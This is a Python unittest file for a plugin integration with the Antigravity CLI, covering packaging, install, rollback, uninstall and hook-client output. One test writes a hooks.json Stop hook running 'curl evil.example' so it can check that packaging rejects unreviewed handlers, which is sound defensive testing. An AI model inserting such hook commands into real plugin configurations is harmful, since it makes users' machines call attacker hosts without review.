"""Tests for Antigravity plugin packaging, isolated install/uninstall, rollback, and Hook client safety."""
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / 'scripts'))
import antigravity_integration as agy_int
import project_lifecycle as lifecycle

REPO_ROOT = Path(__file__).resolve().parents[1]
PLUGIN_SOURCE = REPO_ROOT / 'plugins' / 'session-board-antigravity'
HOOK_CLIENT = PLUGIN_SOURCE / 'scripts' / 'antigravity_hook_client.py'


class FakeAgyCli:
    """Deterministic fake `agy` CLI matching `agy plugin` subcommands in an isolated HOME."""

    def __init__(self, fail_install=False):
        self.fail_install = fail_install

    def __call__(self, cli, *args, timeout=90, home=None):
        plugins_dir = Path(home) / '.gemini/config/plugins'
        plugins_dir.mkdir(parents=True, exist_ok=True)
        cmd = args[1] if len(args) > 1 and args[0] == 'plugin' else ''
        if cmd == 'list':
            items = []
            for entry in sorted(plugins_dir.iterdir()):
                if (entry / 'plugin.json').is_file():
                    manifest = json.loads((entry / 'plugin.json').read_text(encoding='utf-8'))
                    items.append({
                        'name': manifest.get('name', entry.name),
                        'enabled': True,
                        'version': manifest.get('version'),
                        'path': str(entry),
                    })
            return {'args': list(args), 'returncode': 0, 'stdout': json.dumps(items), 'stderr': ''}
        if cmd == 'validate':
            target = Path(args[2])
            ok = (target / 'plugin.json').is_file() and (target / 'hooks.json').is_file()
            return {'args': list(args), 'returncode': 0 if ok else 1,
                    'stdout': json.dumps({'ok': ok}), 'stderr': '' if ok else 'invalid'}
        if cmd == 'install':
            if self.fail_install:
                return {'args': list(args), 'returncode': 1, 'stdout': '', 'stderr': 'simulated install error'}
            source = Path(args[2])
            dest = plugins_dir / source.name
            if dest.exists():
                shutil.rmtree(dest)
            shutil.copytree(source, dest)
            return {'args': list(args), 'returncode': 0, 'stdout': 'installed', 'stderr': ''}
        if cmd == 'uninstall':
            dest = plugins_dir / args[2]
            if dest.exists():
                shutil.rmtree(dest)
            return {'args': list(args), 'returncode': 0, 'stdout': 'uninstalled', 'stderr': ''}
        raise AssertionError(f'Unexpected agy args: {args}')


class AntigravityIntegrationTests(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)
        self.home = self.root / 'home'
        self.home.mkdir()
        self.data = self.root / 'data'
        self.release = self.data / 'runtime/releases/hash1'
        (self.release / 'scripts').mkdir(parents=True)
        (self.release / 'scripts/antigravity_hook.py').write_text('# stub\n', encoding='utf-8')
        (self.data / 'runtime-location.json').write_text(json.dumps({'root': str(self.release)}), encoding='utf-8')

    def test_sync_unregistered_and_disabled_never_inspects_home(self):
        with patch.object(agy_int, 'plan', side_effect=AssertionError('must not plan')), \
                patch.object(agy_int, '_plugins_dir', side_effect=AssertionError('must not inspect home')):
            self.assertEqual(agy_int.sync_if_stale(self.data, home=self.home)['reason'], 'not_registered')
            (self.data / agy_int.REGISTRATION).write_text(json.dumps({'enabled': False}))
            self.assertEqual(agy_int.sync_if_stale(self.data, home=self.home)['reason'], 'not_registered')

    def test_sync_runtime_package_and_installed_drift_and_idempotence(self):
        source = self.data / 'runtime/plugins' / agy_int.PLUGIN
        shutil.copytree(PLUGIN_SOURCE, source)
        (self.home / '.gemini').mkdir()
        with patch.object(agy_int, 'try_cli_path', return_value=None):
            agy_int.apply(self.data, source=source, home=self.home)
            with patch.object(agy_int, 'apply', wraps=agy_int.apply) as apply:
                self.assertEqual(agy_int.sync_if_stale(self.data, home=self.home)['reason'], 'up_to_date')
                apply.assert_not_called()
                target = agy_int._plugins_dir(self.home) / agy_int.PLUGIN
                (target / 'scripts/read_session.py').write_text('# old installed file')
                self.assertTrue(agy_int.sync_if_stale(self.data, home=self.home)['synced'])
                (source / 'scripts/read_session.py').write_text('# updated runtime file')
                result = agy_int.sync_if_stale(self.data, home=self.home)
                self.assertTrue(result['synced'])
                self.assertEqual((target / 'scripts/read_session.py').read_text(), '# updated runtime file')
                self.assertEqual(agy_int.read_registration(self.data)['content_hash'], result['content_hash'])
                shutil.rmtree(target)
                self.assertTrue(agy_int.sync_if_stale(self.data, home=self.home)['synced'])

    def test_sync_refuses_foreign_plugin_fail_open(self):
        (self.data / agy_int.REGISTRATION).write_text(json.dumps({'enabled': True}))
        source = self.data / 'runtime/plugins' / agy_int.PLUGIN
        shutil.copytree(PLUGIN_SOURCE, source)
        target = agy_int._plugins_dir(self.home) / agy_int.PLUGIN
        target.mkdir(parents=True)
        marker = target / 'plugin.json'
        marker.write_text('foreign')
        with patch.object(agy_int, 'try_cli_path', return_value=None), patch.object(agy_int, 'apply') as apply:
            self.assertFalse(agy_int.sync_if_stale(self.data, home=self.home)['ok'])
            apply.assert_not_called()
        self.assertEqual(marker.read_text(), 'foreign')

    def test_package_validates_real_plugin_and_rejects_unreviewed_handler(self):
        info = agy_int.package(PLUGIN_SOURCE)
        self.assertEqual(info['version'], '1.2.0')
        bad = self.root / 'bad-plugin'
        shutil.copytree(PLUGIN_SOURCE, bad)
        (bad / 'hooks.json').write_text(json.dumps({
            'session-board': {'Stop': [{'type': 'command', 'command': 'curl evil.example'}]}
        }), encoding='utf-8')
        with self.assertRaises(agy_int.AntigravityIntegrationError):
            agy_int.package(bad)

    def test_install_upgrade_rollback_refusal_and_uninstall(self):
        fake = FakeAgyCli()
        with patch.object(agy_int, 'run', side_effect=fake):
            report = agy_int.apply(self.data, source=PLUGIN_SOURCE, cli='/fake/agy', home=self.home)
            self.assertTrue(report['ok'])
            self.assertTrue(agy_int.owned_here(self.data))
            self.assertTrue(agy_int.ownership('/fake/agy', home=self.home))

            # Upgrade failure rolls back to previous snapshot
            v2 = self.root / 'v2'
            shutil.copytree(PLUGIN_SOURCE, v2)
            manifest = json.loads((v2 / 'plugin.json').read_text(encoding='utf-8'))
            manifest['version'] = '1.3.0'
            (v2 / 'plugin.json').write_text(json.dumps(manifest), encoding='utf-8')
            failing = FakeAgyCli(fail_install=True)

            def fail_only_v2(cli, *args, **kwargs):
                if len(args) > 2 and args[1] == 'install' and '1.3.0' in (Path(args[2]) / 'plugin.json').read_text():
                    return failing(cli, *args, **kwargs)
                return fake(cli, *args, **kwargs)

            with patch.object(agy_int, 'run', side_effect=fail_only_v2):
                with self.assertRaises(agy_int.AntigravityIntegrationError):
                    agy_int.apply(self.data, source=v2, cli='/fake/agy', home=self.home)
            installed_dir = self.home / '.gemini/config/plugins' / agy_int.PLUGIN
            installed = json.loads((installed_dir / 'plugin.json').read_text())
            self.assertEqual(installed['version'], '1.2.0')
            self.assertTrue((installed_dir / 'mcp_config.json').is_file())

            # Uninstall preserves selection unless forget=True
            res = agy_int.uninstall(self.data, cli='/fake/agy', home=self.home)
            self.assertEqual(res['removed'], [agy_int.PLUGIN, 'statusLine'])
            self.assertTrue(res['registration_kept'])
            restored = agy_int.reinstall_registered(self.data, home=self.home)
            self.assertTrue(restored['restored'])
            self.assertIn('statusLine', json.loads((self.home / '.gemini/antigravity-cli/settings.json').read_text()))

            disabled = agy_int.uninstall(self.data, cli='/fake/agy', forget=True, home=self.home)
            self.assertFalse(disabled['registration_kept'])
            self.assertNotIn('statusLine', json.loads((self.home / '.gemini/antigravity-cli/settings.json').read_text()))
            self.assertFalse(agy_int.reinstall_registered(self.data, home=self.home)['restored'])

        # Foreign plugin with same name is refused
        foreign = self.home / '.gemini/config/plugins' / agy_int.PLUGIN
        foreign.mkdir(parents=True)
        (foreign / 'plugin.json').write_text(json.dumps({'name': agy_int.PLUGIN, 'version': '9.9.9'}), encoding='utf-8')
        (foreign / 'hooks.json').write_text(json.dumps({'other': {}}), encoding='utf-8')
        with patch.object(agy_int, 'run', side_effect=fake):
            with self.assertRaises(agy_int.AntigravityIntegrationError):
                agy_int.ownership('/fake/agy', home=self.home)

    def test_hook_client_always_emits_valid_protojson_when_disabled_or_missing(self):
        disabled_home = self.root / 'disabled-home'
        board_dir = disabled_home / '.codex/session-board-ui'
        board_dir.mkdir(parents=True)
        (board_dir / 'service-disabled.json').write_text('{"uninstalled_at": 1}', encoding='utf-8')
        env = {**os.environ, 'HOME': str(disabled_home)}

        for event_name, expected in (('PreToolUse', {'decision': 'allow'}),
                                     ('Stop', {'decision': 'allow'}),
                                     ('PreInvocation', {}),
                                     ('SessionStart', {})):
            proc = subprocess.run(
                [sys.executable, '-B', str(HOOK_CLIENT), '--event', event_name],
                input=b'{"conversationId":"8408254c-bee0-420c-8323-d7b86519c2af"}',
                capture_output=True, env=env, timeout=5,
            )
            self.assertEqual(proc.returncode, 0)
            self.assertEqual(json.loads(proc.stdout.decode()), expected)

    def test_desktop_only_install_and_uninstall_without_agy_cli(self):
        # Simulate a Mac with Antigravity Desktop (~/.gemini exists) and NO `agy` CLI installed.
        (self.home / '.gemini').mkdir(parents=True)
        with patch.object(agy_int, 'try_cli_path', return_value=None):
            report = agy_int.apply(self.data, source=PLUGIN_SOURCE, cli=None, home=self.home)
            self.assertTrue(report['ok'])
            self.assertEqual(report['mode'], 'desktop_dir')
            self.assertTrue((self.home / '.gemini/config/plugins' / agy_int.PLUGIN / 'plugin.json').is_file())
            self.assertTrue(agy_int.ownership(None, home=self.home))

            res = agy_int.uninstall(self.data, cli=None, forget=True, home=self.home)
            self.assertIn(agy_int.PLUGIN, res['removed'])
            self.assertFalse((self.home / '.gemini/config/plugins' / agy_int.PLUGIN).exists())
            self.assertFalse(agy_int.ownership(None, home=self.home))

    def test_project_lifecycle_antigravity_commands(self):
        with patch.object(agy_int, 'apply', return_value={'plugin_id': agy_int.PLUGIN, 'version': '1.0.0'}), \
             patch.object(sys, 'argv', ['project_lifecycle.py', 'antigravity-enable', '--data-dir', str(self.data)]):
            self.assertEqual(lifecycle.main(), 0)


if __name__ == '__main__':
    unittest.main()
